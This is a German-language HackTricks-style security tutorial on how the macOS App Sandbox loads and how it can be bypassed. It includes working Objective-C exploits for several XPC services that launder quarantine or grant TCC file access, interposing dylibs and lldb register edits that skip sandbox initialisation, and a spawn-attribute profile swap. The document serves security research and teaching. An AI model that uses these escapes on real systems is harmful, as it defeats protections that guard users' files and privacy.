# <span class="translation-source-anchor" id="macos-sandbox-debug--bypass"></span>macOS-Sandbox: Debugging und Umgehung

{{#include ../../../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="sandbox-loading-process"></span>Ladevorgang der Sandbox

<figure><img src="../../../../../images/image (901).png" alt=""><figcaption><p>Bild von <a href="http://newosxbook.com/files/HITSB.pdf">http://newosxbook.com/files/HITSB.pdf</a></p></figcaption></figure>

Im vorherigen Bild ist zu sehen, **wie die Sandbox geladen wird** , wenn eine Anwendung mit der Berechtigung **`com.apple.security.app-sandbox`** gestartet wird.

Der Compiler verknüpft `/usr/lib/libSystem.B.dylib` mit der Binärdatei.

Anschließend ruft **`libSystem.B`** mehrere Funktionen auf, bis **`xpc_pipe_routine`** die Berechtigungen der Anwendung an **`securityd`** sendet. Securityd prüft, ob der Prozess in der Sandbox unter Quarantäne gestellt werden soll, und stellt ihn gegebenenfalls unter Quarantäne.\
Schließlich wird die Sandbox durch einen Aufruf von **`__sandbox_ms`** aktiviert, der **`__mac_syscall`** aufruft.<sup>[[1]](#references)[[3]](#references)</sup>

## <span class="translation-source-anchor" id="possible-bypasses"></span>Mögliche Umgehungen

### <span class="translation-source-anchor" id="bypassing-quarantine-attribute"></span>Quarantäne-Attribut umgehen

**Von sandboxgeschützten Prozessen erstellte Dateien** erhalten das **Quarantäne-Attribut** , um ein Entkommen aus der Sandbox zu verhindern: Wenn Sie eine neue Anwendung ablegen und versuchen, sie zu starten, hält das Quarantäne-Flag sie davon ab. Daher gilt: **Wenn Sie eine Datei oder einen Ordner *ohne* Quarantäne-Attribut ablegen können, können Sie der App Sandbox entkommen** – legen Sie einfach ein `.app`-Paket ab und starten Sie es mit `open`, denn der neu gestartete Prozess läuft unter LaunchServices und nicht in Ihrer Sandbox.

Eine zuverlässige Möglichkeit, eine **nicht unter Quarantäne stehende Datei ablegen** zu können, besteht darin, **einen anderen Prozess die Datei erstellen zu lassen**. Wie Mickey Jin in [**A New Era of macOS Sandbox Escapes**](https://jhftss.github.io/A-New-Era-of-macOS-Sandbox-Escapes/) dokumentiert, versieht die **App Sandbox** abgelegte Dateien mit einem Quarantäne-Attribut, **XPC-Dienste, die in der Service Sandbox laufen, hingegen nicht**. Mehrere nicht authentifizierte XPC-Dienste ließen sich daher als Primitive zur „Quarantäne-Wäsche“ nutzen:<sup>[[4]](#references)</sup>

- **CVE-2023-27944** (`TrialArchivingService`) und **CVE-2023-32414** (`ArchiveService`): Sie entpacken ein von einer sandboxgeschützten App übergebenes Archiv an einem frei wählbaren Ort, **ohne das Quarantäne-xattr auf den entpackten Inhalt zu übertragen** .
- **CVE-2023-42977** (`PerfPowerServicesSignpostReader`): Ein Path-Traversal-Fehler in `submitSignpostDataWithConfig:` ermöglichte das Erstellen **beliebiger Verzeichnisse ohne Quarantäne-Attribut** – genug, um außerhalb des Containers die vollständige Struktur eines `.app`-Pakets anzulegen.
- **CVE-2024-27864** (`diskimagescontroller.xpc`): Bindet ein unter Quarantäne stehendes DMG ein, **ohne das resultierende Gerät unter Quarantäne zu stellen**, sodass sich die Apps auf dem eingebundenen Volume starten lassen.

> [!TIP]
> Beim Entpacken wird üblicherweise **das Ausführungsberechtigungsbit entfernt**. Die bei CVE-2023-27944 verwendete Behelfslösung bestand darin, als Hauptprogramm des Pakets einen **symbolischen Link** zu einer vorhandenen signierten System-Binärdatei (z. B. `/System/Library/CoreServices/Automator Application Stub`) anzulegen, wodurch es sich starten lässt, ohne dass eine abgelegte Datei `+x` benötigt.

> [!CAUTION]
> Der Grund, warum dies funktioniert, ist, dass die Prüfung durch das **Flag des gestarteten Objekts** bestimmt wird: *„Wenn eine App oder anderer ausführbarer Code über den Finder oder die grafische Oberfläche gestartet wird, prüft macOS vor dem Laden das Quarantäne-Flag“*, und erst danach *„wird es Gatekeeper für die vollständigen Sicherheitsprüfungen beim ersten Start übergeben“* ([Erklärung: Quarantäne](https://eclecticlight.co/2021/12/11/explainer-quarantine/)). Kein Flag für das gestartete Paket bedeutet keine Gatekeeper-Prüfung – genau diese Möglichkeit bieten die oben genannten CVEs.<sup>[[5]](#references)</sup>
>
> Beachten Sie, dass Sie ein `.app`-Paket, das bereits zum Ausführen freigegeben wurde (es besitzt ein Quarantäne-xattr mit gesetztem Flag „zum Ausführen freigegeben“), ebenfalls missbrauchen könnten … außer, dass Sie nun nicht mehr in **`.app`** -Pakete schreiben können, sofern Sie keine privilegierten TCC-Berechtigungen haben (die Sie innerhalb einer Sandbox nicht haben werden).

### <span class="translation-source-anchor" id="abusing-open-functionality"></span>Missbrauch der Open-Funktionalität

In den [**letzten Beispielen zur Umgehung der Word-Sandbox**](macos-office-sandbox-bypasses.md#word-sandbox-bypass-via-login-items-and-.zshenv) ist zu sehen, wie sich die **`open`** -CLI-Funktionalität missbrauchen lässt, um die Sandbox zu umgehen.


{{#ref}}
macos-office-sandbox-bypasses.md
{{#endref}}

### Launch-Agents/Daemons

Selbst wenn eine Anwendung **für die Ausführung in einer Sandbox vorgesehen ist** (`com.apple.security.app-sandbox`), lässt sich die Sandbox umgehen, wenn sie beispielsweise **über einen LaunchAgent gestartet wird** (`~/Library/LaunchAgents`).\
Wie in [**diesem Beitrag**](https://www.vicarius.io/vsociety/posts/cve-2023-26818-sandbox-macos-tcc-bypass-w-telegram-using-dylib-injection-part-2-3?q=CVE-2023-26818) erläutert, kannst du eine Anwendung, die in einer Sandbox ausgeführt wird, automatisch als LaunchAgent starten lassen, um Persistenz zu erreichen, und möglicherweise über DyLib-Umgebungsvariablen schädlichen Code einschleusen.<sup>[[6]](#references)</sup>

### <span class="translation-source-anchor" id="abusing-auto-start-locations"></span>Autostart-Orte missbrauchen

Wenn ein Sandbox-Prozess an einen Ort **schreiben** kann, an dem **später eine Anwendung außerhalb der Sandbox die Binärdatei ausführt**, kann er die Sandbox verlassen, indem er die Binärdatei einfach dort **ablegt** . Gute Beispiele für solche Orte sind `~/Library/LaunchAgents` oder `/System/Library/LaunchDaemons`.

Dazu können sogar **zwei Schritte** erforderlich sein: Ein Prozess mit einer **weniger restriktiven Sandbox** (`file-read*`, `file-write*`) führt deinen Code aus, der dann tatsächlich an einen Ort schreibt, an dem er **außerhalb der Sandbox ausgeführt wird**.

Auf dieser Seite findest du Informationen zu **Autostart-Orten**:


{{#ref}}
../../../../macos-auto-start-locations.md
{{#endref}}

### <span class="translation-source-anchor" id="abusing-other-processes"></span>Andere Prozesse missbrauchen

Wenn du von einem Sandbox-Prozess aus **andere Prozesse kompromittieren** kannst, die in weniger restriktiven Sandboxes (oder ohne Sandbox) ausgeführt werden, kannst du in deren Sandboxes ausbrechen:


{{#ref}}
../../../macos-proces-abuse/
{{#endref}}

### <span class="translation-source-anchor" id="available-system-and-user-mach-services"></span>Verfügbare Mach-Dienste für System und Benutzer

Die Sandbox erlaubt auch die Kommunikation mit bestimmten **Mach-Diensten** über XPC, die im Profil `application.sb` definiert sind. Wenn du einen dieser Dienste **missbrauchen** kannst, kannst du möglicherweise **die Sandbox verlassen**.

Wie in [dieser Analyse](https://jhftss.github.io/A-New-Era-of-macOS-Sandbox-Escapes/) angegeben, sind die Informationen zu Mach-Diensten in `/System/Library/xpc/launchd.plist` gespeichert. Alle Mach-Dienste für System und Benutzer lassen sich finden, indem du in dieser Datei nach `<string>System</string>` und `<string>User</string>` suchst.<sup>[[4]](#references)</sup>

Außerdem lässt sich prüfen, ob ein Mach-Dienst für eine Sandbox-Anwendung verfügbar ist, indem man `bootstrap_look_up` aufruft:

```objectivec
void checkService(const char *serviceName) {
    mach_port_t service_port = MACH_PORT_NULL;
    kern_return_t err = bootstrap_look_up(bootstrap_port, serviceName, &service_port);
    if (!err) {
      NSLog(@"available service:%s", serviceName);
      mach_port_deallocate(mach_task_self_, service_port);
    }
}

void print_available_xpc(void) {
    NSDictionary<NSString*, id>* dict = [NSDictionary dictionaryWithContentsOfFile:@"/System/Library/xpc/launchd.plist"];
    NSDictionary<NSString*, id>* launchDaemons = dict[@"LaunchDaemons"];
    for (NSString* key in launchDaemons) {
      NSDictionary<NSString*, id>* job = launchDaemons[key];
      NSDictionary<NSString*, id>* machServices = job[@"MachServices"];
      for (NSString* serviceName in machServices) {
          checkService(serviceName.UTF8String);
      }
    }
}
```

### <span class="translation-source-anchor" id="available-pid-mach-services"></span>Verfügbare PID-Mach-Dienste

Diese Mach-Dienste wurden erstmals genutzt, um in [dieser Analyse aus der Sandbox auszubrechen](https://jhftss.github.io/A-New-Era-of-macOS-Sandbox-Escapes/). Damals waren **alle XPC-Dienste, die von einer Anwendung und ihrem Framework benötigt wurden** , in der PID-Domäne der App sichtbar (dies sind Mach-Dienste mit `ServiceType` gleich `Application`).<sup>[[4]](#references)</sup>

Um einen **XPC-Dienst in einer PID-Domäne zu kontaktieren**, muss er lediglich mit einer Zeile wie der folgenden in der App registriert werden:

```objectivec
[[NSBundle bundleWithPath:@“/System/Library/PrivateFrameworks/ShoveService.framework"]load];
```

Außerdem lassen sich alle Mach-Dienste vom Typ **Application** finden, indem du in `System/Library/xpc/launchd.plist` nach `<string>Application</string>` suchst.

Eine weitere Möglichkeit, gültige XPC-Dienste zu finden, besteht darin, die folgenden zu überprüfen:

```bash
find /System/Library/Frameworks -name "*.xpc"
find /System/Library/PrivateFrameworks -name "*.xpc"
```

Mehrere Beispiele für den Missbrauch dieser Technik findest du in der [**ursprünglichen Analyse**](https://jhftss.github.io/A-New-Era-of-macOS-Sandbox-Escapes/). Im Folgenden sind einige zusammengefasste Beispiele aufgeführt.<sup>[[4]](#references)</sup>

#### /System/Library/PrivateFrameworks/StorageKit.framework/XPCServices/storagekitfsrunner.xpc

Dieser Dienst lässt jede XPC-Verbindung zu, indem er stets `YES` zurückgibt, und die Methode `runTask:arguments:withReply:` führt einen beliebigen Befehl mit beliebigen Parametern aus.

Der Exploit war „so einfach wie folgt“:

```objectivec
@protocol SKRemoteTaskRunnerProtocol
-(void)runTask:(NSURL *)task arguments:(NSArray *)args withReply:(void (^)(NSNumber *, NSError *))reply;
@end

void exploit_storagekitfsrunner(void) {
    [[NSBundle bundleWithPath:@"/System/Library/PrivateFrameworks/StorageKit.framework"] load];
    NSXPCConnection * conn = [[NSXPCConnection alloc] initWithServiceName:@"com.apple.storagekitfsrunner"];
    conn.remoteObjectInterface = [NSXPCInterface interfaceWithProtocol:@protocol(SKRemoteTaskRunnerProtocol)];
    [conn setInterruptionHandler:^{NSLog(@"connection interrupted!");}];
    [conn setInvalidationHandler:^{NSLog(@"connection invalidated!");}];
    [conn resume];
    
    [[conn remoteObjectProxy] runTask:[NSURL fileURLWithPath:@"/usr/bin/touch"] arguments:@[@"/tmp/sbx"] withReply:^(NSNumber *bSucc, NSError *error) {
        NSLog(@"run task result:%@, error:%@", bSucc, error);
    }];
}
```

#### /System/Library/PrivateFrameworks/AudioAnalyticsInternal.framework/XPCServices/AudioAnalyticsHelperService.xpc

Dieser XPC-Dienst ließ jeden Client zu, indem er stets `YES` zurückgab, und die Methode `createZipAtPath:hourThreshold:withReply:` nahm den Pfad zu einem Ordner entgegen und komprimierte ihn in eine ZIP-Datei.

Daher ist es möglich, eine gefälschte App-Ordnerstruktur zu erstellen, sie zu komprimieren und anschließend zu entpacken und auszuführen, um die Sandbox zu verlassen, da die neuen Dateien nicht das Quarantäneattribut haben.

Der Exploit war:

```objectivec
@protocol AudioAnalyticsHelperServiceProtocol
-(void)pruneZips:(NSString *)path hourThreshold:(int)threshold withReply:(void (^)(id *))reply;
-(void)createZipAtPath:(NSString *)path hourThreshold:(int)threshold withReply:(void (^)(id *))reply;
@end
void exploit_AudioAnalyticsHelperService(void) {
    NSString *currentPath = NSTemporaryDirectory();
    chdir([currentPath UTF8String]);
    NSLog(@"======== preparing payload at the current path:%@", currentPath);
    system("mkdir -p compressed/poc.app/Contents/MacOS; touch 1.json");
    [@"#!/bin/bash\ntouch /tmp/sbx\n" writeToFile:@"compressed/poc.app/Contents/MacOS/poc" atomically:YES encoding:NSUTF8StringEncoding error:0];
    system("chmod +x compressed/poc.app/Contents/MacOS/poc");
    
    [[NSBundle bundleWithPath:@"/System/Library/PrivateFrameworks/AudioAnalyticsInternal.framework"] load];
    NSXPCConnection * conn = [[NSXPCConnection alloc] initWithServiceName:@"com.apple.internal.audioanalytics.helper"];
    conn.remoteObjectInterface = [NSXPCInterface interfaceWithProtocol:@protocol(AudioAnalyticsHelperServiceProtocol)];
    [conn resume];
    
    [[conn remoteObjectProxy] createZipAtPath:currentPath hourThreshold:0 withReply:^(id *error){
        NSDirectoryEnumerator *dirEnum = [[[NSFileManager alloc] init] enumeratorAtPath:currentPath];
        NSString *file;
        while ((file = [dirEnum nextObject])) {
            if ([[file pathExtension] isEqualToString: @"zip"]) {
                // open the zip
                NSString *cmd = [@"open " stringByAppendingString:file];
                system([cmd UTF8String]);

                sleep(3); // wait for decompression and then open the payload (poc.app)
                NSString *cmd2 = [NSString stringWithFormat:@"open /Users/%@/Downloads/%@/poc.app", NSUserName(), [file stringByDeletingPathExtension]];
                system([cmd2 UTF8String]);
                break;
            }
        }
    }];
}
```

#### /System/Library/PrivateFrameworks/WorkflowKit.framework/XPCServices/ShortcutsFileAccessHelper.xpc

Dieser XPC-Dienst ermöglicht es, dem XPC-Client über die Methode `extendAccessToURL:completion:`, die jede Verbindung akzeptierte, Lese- und Schreibzugriff auf eine beliebige URL zu gewähren. Da der XPC-Dienst über FDA verfügt, lassen sich diese Berechtigungen missbrauchen, um TCC vollständig zu umgehen.

Der Exploit war:

```objectivec
@protocol WFFileAccessHelperProtocol
- (void) extendAccessToURL:(NSURL *) url completion:(void (^) (FPSandboxingURLWrapper *, NSError *))arg2;
@end
typedef int (*PFN)(const char *);
void expoit_ShortcutsFileAccessHelper(NSString *target) {
    [[NSBundle bundleWithPath:@"/System/Library/PrivateFrameworks/WorkflowKit.framework"]load];
    NSXPCConnection * conn = [[NSXPCConnection alloc] initWithServiceName:@"com.apple.WorkflowKit.ShortcutsFileAccessHelper"];
    conn.remoteObjectInterface = [NSXPCInterface interfaceWithProtocol:@protocol(WFFileAccessHelperProtocol)];
    [conn.remoteObjectInterface setClasses:[NSSet setWithArray:@[[NSError class], objc_getClass("FPSandboxingURLWrapper")]] forSelector:@selector(extendAccessToURL:completion:) argumentIndex:0 ofReply:1];
    [conn resume];
    
    [[conn remoteObjectProxy] extendAccessToURL:[NSURL fileURLWithPath:target] completion:^(FPSandboxingURLWrapper *fpWrapper, NSError *error) {
        NSString *sbxToken = [[NSString alloc] initWithData:[fpWrapper scope] encoding:NSUTF8StringEncoding];
        NSURL *targetURL = [fpWrapper url];
        
        void *h = dlopen("/usr/lib/system/libsystem_sandbox.dylib", 2);
        PFN sandbox_extension_consume = (PFN)dlsym(h, "sandbox_extension_consume");
        if (sandbox_extension_consume([sbxToken UTF8String]) == -1)
            NSLog(@"Fail to consume the sandbox token:%@", sbxToken);
        else {
            NSLog(@"Got the file R&W permission with sandbox token:%@", sbxToken);
            NSLog(@"Read the target content:%@", [NSData dataWithContentsOfURL:targetURL]);
        }
    }];
}
```

### <span class="translation-source-anchor" id="static-compiling--dynamically-linking"></span>Statische Kompilierung und dynamische Verknüpfung

[**Diese Forschung**](https://saagarjha.com/blog/2020/05/20/mac-app-store-sandbox-escape/) entdeckte zwei Möglichkeiten, die Sandbox zu umgehen. Die Sandbox wird im Userspace angewendet, wenn die Bibliothek **libSystem** geladen wird. Könnte eine Binärdatei deren Laden vermeiden, würde sie nie in eine Sandbox eingeschlossen werden:<sup>[[2]](#references)</sup>

- Wäre die Binärdatei **vollständig statisch kompiliert**, könnte sie das Laden dieser Bibliothek vermeiden.
- Wenn die **Binärdatei keine Bibliotheken laden müsste** (weil sich der Linker ebenfalls in libSystem befindet), müsste sie libSystem nicht laden.

### Shellcodes

Beachten Sie, dass **sogar Shellcodes** unter ARM64 mit `libSystem.dylib` verknüpft werden müssen:

```bash
ld -o shell shell.o -macosx_version_min 13.0
ld: dynamic executables or dylibs must link with libSystem.dylib for architecture arm64
```

### <span class="translation-source-anchor" id="not-inherited-restrictions"></span>Nicht vererbte Einschränkungen

Wie im **[Bonus dieses Artikels](https://jhftss.github.io/A-New-Era-of-macOS-Sandbox-Escapes/)** erläutert, lässt sich eine Sandbox-Einschränkung wie diese:<sup>[[4]](#references)</sup>

```
(version 1)
(allow default)
(deny file-write* (literal "/private/tmp/sbx"))
```

umgehen, indem ein neuer Prozess beispielsweise Folgendes ausführt:

```bash
mkdir -p /tmp/poc.app/Contents/MacOS
echo '#!/bin/sh\n touch /tmp/sbx' > /tmp/poc.app/Contents/MacOS/poc
chmod +x /tmp/poc.app/Contents/MacOS/poc
open /tmp/poc.app
```

Dieser neue Prozess übernimmt jedoch natürlich keine Berechtigungen oder Privilegien vom übergeordneten Prozess.

### <span class="translation-source-anchor" id="replacing-an-inherited-sandbox-with-spawn-attributes-older-macos"></span>Eine geerbte Sandbox mit Spawn-Attributen ersetzen (ältere macOS-Versionen)

Ein normaler `posix_spawn()`-Kindprozess erbt die Sandbox seines übergeordneten Prozesses. Bei macOS-Builds vor der Fehlerbehebung vom Februar 2026 konnte ein Sandbox-geschützter übergeordneter Prozess stattdessen einen **integrierten Profilnamen** an die MAC-Richtlinie `Sandbox` über `posix_spawnattr_setmacpolicyinfo_np()` übergeben. Der Kindprozess erhielt dann dieses Profil *anstelle* der Einschränkungen des übergeordneten Prozesses. Das integrierte Profil `no-network` erlaubte weiterhin den Zugriff auf das Home-Verzeichnis des Benutzers, sodass ein Kindprozess wie `/bin/bash` auf Dateien zugreifen konnte, auf die der übergeordnete App-Sandbox-Prozess keinen Zugriff hatte. Dies unterscheidet sich vom [LaunchServices-`open`-Weg](#not-inherited-restrictions), bei dem ein separater Dienst den Prozess startet. Unter [MACF-richtlinienspezifische Spawn-Attribute](../../macos-macf-mandatory-access-control-framework.md#policy-specific-spawn-attributes-as-a-macf-input) finden Sie den allgemeinen Eingabepfad.<sup>[[7]](#references)</sup>

Um die Grenze auf einem **betroffenen, isolierten macOS-Host** zu testen, erstellen Sie im Benutzerverzeichnis außerhalb des App-Containers eine harmlose Canary-Datei. Führen Sie dasselbe Kind zunächst von einem bereits sandboxed übergeordneten Prozess mit gewöhnlichem `posix_spawn()` und anschließend mit einem Sandbox-Spawn-Attribut-Blob aus, der `no-network` auswählt; vergleichen Sie, ob das Kind die Canary-Datei lesen kann. Das folgende Fragment verwendet die private Definition `sandbox_spawnattr_t` und die Funktionsdeklarationen aus Siguza's [Beispiel-Launcher](https://gist.github.com/Siguza/e9e6e2387b11ee5aec1b1c27c60d43ec). Fügen Sie bei der Integration in eine Test-App eine reguläre Fehlerbehandlung hinzu.<sup>[[7]](#references)[[8]](#references)</sup>

```c
sandbox_spawnattr_t sb;
posix_spawnattr_t attr;
pid_t pid;
char *argv[] = {"/bin/bash", "-c", "cat \"$HOME/sandbox-canary.txt\"", NULL};
sandbox_spawnattrs_init(&sb);
sandbox_spawnattrs_setprofilename(&sb, "no-network");
posix_spawnattr_init(&attr);
posix_spawnattr_setmacpolicyinfo_np(&attr, "Sandbox", &sb, sizeof(sb));
int err = posix_spawn(&pid, "/bin/bash", NULL, &attr, argv, environ);
if (!err) waitpid(pid, NULL, 0);
```

Ein erfolgreicher Rückgabewert von `posix_spawn()` beweist keinen Ausbruch: Prüfen Sie den **effektiven Dateizugriff des Kindes** im Vergleich zum normalen Ausgangswert eines Kindes. Gepatchte Systeme lehnen ein angefordertes integriertes Profil von einem bereits sandboxed Aufrufer ab, sofern dieser nicht über das private Entitlement `com.apple.private.security.sandbox-spawnattrs` verfügt. Betrachten Sie dieses historische Verhalten nicht als aktuellen Bypass.<sup>[[7]](#references)</sup>

### <span class="translation-source-anchor" id="entitlements"></span>Berechtigungen

Beachten Sie, dass manche **Aktionen** möglicherweise **von der Sandbox erlaubt** werden, wenn eine Anwendung über ein bestimmtes **Entitlement** verfügt, wie etwa in:

```scheme
(when (entitlement "com.apple.security.network.client")
      (allow network-outbound (remote ip))
      (allow mach-lookup
             (global-name "com.apple.airportd")
             (global-name "com.apple.cfnetwork.AuthBrokerAgent")
             (global-name "com.apple.cfnetwork.cfnetworkagent")
             [...]
```

### Interposting-Bypass

Weitere Informationen zu **Interposting** finden Sie unter:


{{#ref}}
../../../macos-proces-abuse/macos-function-hooking.md
{{#endref}}

#### <span class="translation-source-anchor" id="interpost-_libsecinit_initializer-to-prevent-the-sandbox"></span>Schalte `_libsecinit_initializer` dazwischen, um die Sandbox zu umgehen

```c
// gcc -dynamiclib interpose.c -o interpose.dylib

#include <stdio.h>

void _libsecinit_initializer(void);

void overriden__libsecinit_initializer(void) {
    printf("_libsecinit_initializer called\n");
}

__attribute__((used, section("__DATA,__interpose"))) static struct {
	void (*overriden__libsecinit_initializer)(void);
	void (*_libsecinit_initializer)(void);
}
_libsecinit_initializer_interpose = {overriden__libsecinit_initializer, _libsecinit_initializer};
```

```bash
DYLD_INSERT_LIBRARIES=./interpose.dylib ./sand
_libsecinit_initializer called
Sandbox Bypassed!
```

#### <span class="translation-source-anchor" id="interpost-__mac_syscall-to-prevent-the-sandbox"></span>`__mac_syscall` per Interposting einschleusen, um die Sandbox zu umgehen

```c:interpose.c
// gcc -dynamiclib interpose.c -o interpose.dylib

#include <stdio.h>
#include <string.h>

// Forward Declaration
int __mac_syscall(const char *_policyname, int _call, void *_arg);

// Replacement function
int my_mac_syscall(const char *_policyname, int _call, void *_arg) {
    printf("__mac_syscall invoked. Policy: %s, Call: %d\n", _policyname, _call);
    if (strcmp(_policyname, "Sandbox") == 0 && _call == 0) {
        printf("Bypassing Sandbox initiation.\n");
        return 0; // pretend we did the job without actually calling __mac_syscall
    }
    // Call the original function for other cases
    return __mac_syscall(_policyname, _call, _arg);
}

// Interpose Definition
struct interpose_sym {
    const void *replacement;
    const void *original;
};

// Interpose __mac_syscall with my_mac_syscall
__attribute__((used)) static const struct interpose_sym interposers[] __attribute__((section("__DATA, __interpose"))) = {
    { (const void *)my_mac_syscall, (const void *)__mac_syscall },
};
```

```bash
DYLD_INSERT_LIBRARIES=./interpose.dylib ./sand

__mac_syscall invoked. Policy: Sandbox, Call: 2
__mac_syscall invoked. Policy: Sandbox, Call: 2
__mac_syscall invoked. Policy: Sandbox, Call: 0
Bypassing Sandbox initiation.
__mac_syscall invoked. Policy: Quarantine, Call: 87
__mac_syscall invoked. Policy: Sandbox, Call: 4
Sandbox Bypassed!
```

### <span class="translation-source-anchor" id="debug--bypass-sandbox-with-lldb"></span>Sandbox mit lldb debuggen und umgehen

Kompilieren wir eine Anwendung, die sandboxed sein sollte:

{{#tabs}}
{{#tab name="sand.c"}}

```c
#include <stdlib.h>
int main() {
    system("cat ~/Desktop/del.txt");
}
```

{{#endtab}}

{{#tab name="entitlements.xml"}}

```xml
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "http://www.apple.com/DTDs/PropertyList-1.0.dtd"> <plist version="1.0">
<dict>
<key>com.apple.security.app-sandbox</key>
<true/>
</dict>
</plist>
```

{{#endtab}}

{{#tab name="Info.plist"}}

```xml
<plist version="1.0">
<dict>
    <key>CFBundleIdentifier</key>
    <string>xyz.hacktricks.sandbox</string>
    <key>CFBundleName</key>
    <string>Sandbox</string>
</dict>
</plist>
```

{{#endtab}}
{{#endtabs}}

Kompilieren Sie dann die App:

```bash
# Compile it
gcc -Xlinker -sectcreate -Xlinker __TEXT -Xlinker __info_plist -Xlinker Info.plist sand.c -o sand

# Create a certificate for "Code Signing"

# Apply the entitlements via signing
codesign -s <cert-name> --entitlements entitlements.xml sand
```

> [!CAUTION]
> Die App versucht, die Datei **`~/Desktop/del.txt`** zu **lesen** , was die **Sandbox nicht zulässt**.\
> Erstellen Sie dort eine Datei, denn sobald die Sandbox umgangen ist, kann sie gelesen werden:
>
> ```bash
> echo "Sandbox Bypassed" > ~/Desktop/del.txt
> ```

Debuggen wir die Anwendung, um zu sehen, wann die Sandbox geladen wird:

```bash
# Load app in debugging
lldb ./sand

# Set breakpoint in xpc_pipe_routine
(lldb) b xpc_pipe_routine

# run
(lldb) r

# This breakpoint is reached by different functionalities
# Check in the backtrace is it was de sandbox one the one that reached it
# We are looking for the one libsecinit from libSystem.B, like the following one:
(lldb) bt
* thread #1, queue = 'com.apple.main-thread', stop reason = breakpoint 1.1
  * frame #0: 0x00000001873d4178 libxpc.dylib`xpc_pipe_routine
    frame #1: 0x000000019300cf80 libsystem_secinit.dylib`_libsecinit_appsandbox + 584
    frame #2: 0x00000001874199c4 libsystem_trace.dylib`_os_activity_initiate_impl + 64
    frame #3: 0x000000019300cce4 libsystem_secinit.dylib`_libsecinit_initializer + 80
    frame #4: 0x0000000193023694 libSystem.B.dylib`libSystem_initializer + 272

# To avoid lldb cutting info
(lldb) settings set target.max-string-summary-length 10000

# The message is in the 2 arg of the xpc_pipe_routine function, get it with:
(lldb) p (char *) xpc_copy_description($x1)
(char *) $0 = 0x000000010100a400 "<dictionary: 0x6000026001e0> { count = 5, transaction: 0, voucher = 0x0, contents =\n\t\"SECINITD_REGISTRATION_MESSAGE_SHORT_NAME_KEY\" => <string: 0x600000c00d80> { length = 4, contents = \"sand\" }\n\t\"SECINITD_REGISTRATION_MESSAGE_IMAGE_PATHS_ARRAY_KEY\" => <array: 0x600000c00120> { count = 42, capacity = 64, contents =\n\t\t0: <string: 0x600000c000c0> { length = 14, contents = \"/tmp/lala/sand\" }\n\t\t1: <string: 0x600000c001e0> { length = 22, contents = \"/private/tmp/lala/sand\" }\n\t\t2: <string: 0x600000c000f0> { length = 26, contents = \"/usr/lib/libSystem.B.dylib\" }\n\t\t3: <string: 0x600000c00180> { length = 30, contents = \"/usr/lib/system/libcache.dylib\" }\n\t\t4: <string: 0x600000c00060> { length = 37, contents = \"/usr/lib/system/libcommonCrypto.dylib\" }\n\t\t5: <string: 0x600000c001b0> { length = 36, contents = \"/usr/lib/system/libcompiler_rt.dylib\" }\n\t\t6: <string: 0x600000c00330> { length = 33, contents = \"/usr/lib/system/libcopyfile.dylib\" }\n\t\t7: <string: 0x600000c00210> { length = 35, contents = \"/usr/lib/system/libcorecry"...

# The 3 arg is the address were the XPC response will be stored
(lldb) register read x2
  x2 = 0x000000016fdfd660

# Move until the end of the function
(lldb) finish

# Read the response
## Check the address of the sandbox container in SECINITD_REPLY_MESSAGE_CONTAINER_ROOT_PATH_KEY
(lldb) memory read -f p 0x000000016fdfd660 -c 1
0x16fdfd660: 0x0000600003d04000
(lldb) p (char *) xpc_copy_description(0x0000600003d04000)
(char *) $4 = 0x0000000100204280 "<dictionary: 0x600003d04000> { count = 7, transaction: 0, voucher = 0x0, contents =\n\t\"SECINITD_REPLY_MESSAGE_CONTAINER_ID_KEY\" => <string: 0x600000c04d50> { length = 22, contents = \"xyz.hacktricks.sandbox\" }\n\t\"SECINITD_REPLY_MESSAGE_QTN_PROC_FLAGS_KEY\" => <uint64: 0xaabe660cef067137>: 2\n\t\"SECINITD_REPLY_MESSAGE_CONTAINER_ROOT_PATH_KEY\" => <string: 0x600000c04e10> { length = 65, contents = \"/Users/carlospolop/Library/Containers/xyz.hacktricks.sandbox/Data\" }\n\t\"SECINITD_REPLY_MESSAGE_SANDBOX_PROFILE_DATA_KEY\" => <data: 0x600001704100>: { length = 19027 bytes, contents = 0x0000f000ba0100000000070000001e00350167034d03c203... }\n\t\"SECINITD_REPLY_MESSAGE_VERSION_NUMBER_KEY\" => <int64: 0xaa3e660cef06712f>: 1\n\t\"SECINITD_MESSAGE_TYPE_KEY\" => <uint64: 0xaabe660cef067137>: 2\n\t\"SECINITD_REPLY_FAILURE_CODE\" => <uint64: 0xaabe660cef067127>: 0\n}"

# To bypass the sandbox we need to skip the call to __mac_syscall
# Lets put a breakpoint in __mac_syscall when x1 is 0 (this is the code to enable the sandbox)
(lldb) breakpoint set --name __mac_syscall --condition '($x1 == 0)'
(lldb) c

# The 1 arg is the name of the policy, in this case "Sandbox"
(lldb) memory read -f s $x0
0x19300eb22: "Sandbox"

#
# BYPASS
#

# Due to the previous bp, the process will be stopped in:
Process 2517 stopped
* thread #1, queue = 'com.apple.main-thread', stop reason = breakpoint 1.1
    frame #0: 0x0000000187659900 libsystem_kernel.dylib`__mac_syscall
libsystem_kernel.dylib`:
->  0x187659900 <+0>:  mov    x16, #0x17d
    0x187659904 <+4>:  svc    #0x80
    0x187659908 <+8>:  b.lo   0x187659928               ; <+40>
    0x18765990c <+12>: pacibsp

# To bypass jump to the b.lo address modifying some registers first
(lldb) breakpoint delete 1 # Remove bp
(lldb) register write $pc 0x187659928 #b.lo address
(lldb) register write $x0 0x00
(lldb) register write $x1 0x00
(lldb) register write $x16 0x17d
(lldb) c
Process 2517 resuming
Sandbox Bypassed!
Process 2517 exited with status = 0 (0x00000000)
```

> [!WARNING] > **Selbst bei umgangener Sandbox fragt TCC** den Benutzer, ob er dem Prozess den Zugriff auf Dateien auf dem Schreibtisch erlauben möchte

## <span class="translation-source-anchor" id="references"></span>Quellen

- [1] [Jonathan Levin – The Apple Sandbox: Deeper into the Quagmire (HITB GSEC 2016-Folien)](http://newosxbook.com/files/HITSB.pdf)
- [2] [Saagar Jha – Mac App Store Sandbox Escape](https://saagarjha.com/blog/2020/05/20/mac-app-store-sandbox-escape/)
- [3] [Jonathan Levin – Die Apple-Sandbox: Tiefer im Sumpf (HITB GSEC 2016)](https://www.youtube.com/watch?v=mG715HcDgO8)
- [4] [Mickey Jin – A New Era of macOS Sandbox Escapes](https://jhftss.github.io/A-New-Era-of-macOS-Sandbox-Escapes/) (nicht quarantänisierte Ablagen über XPC-Dienste: CVE-2023-27944, CVE-2023-32414, CVE-2023-42977, CVE-2024-27864)
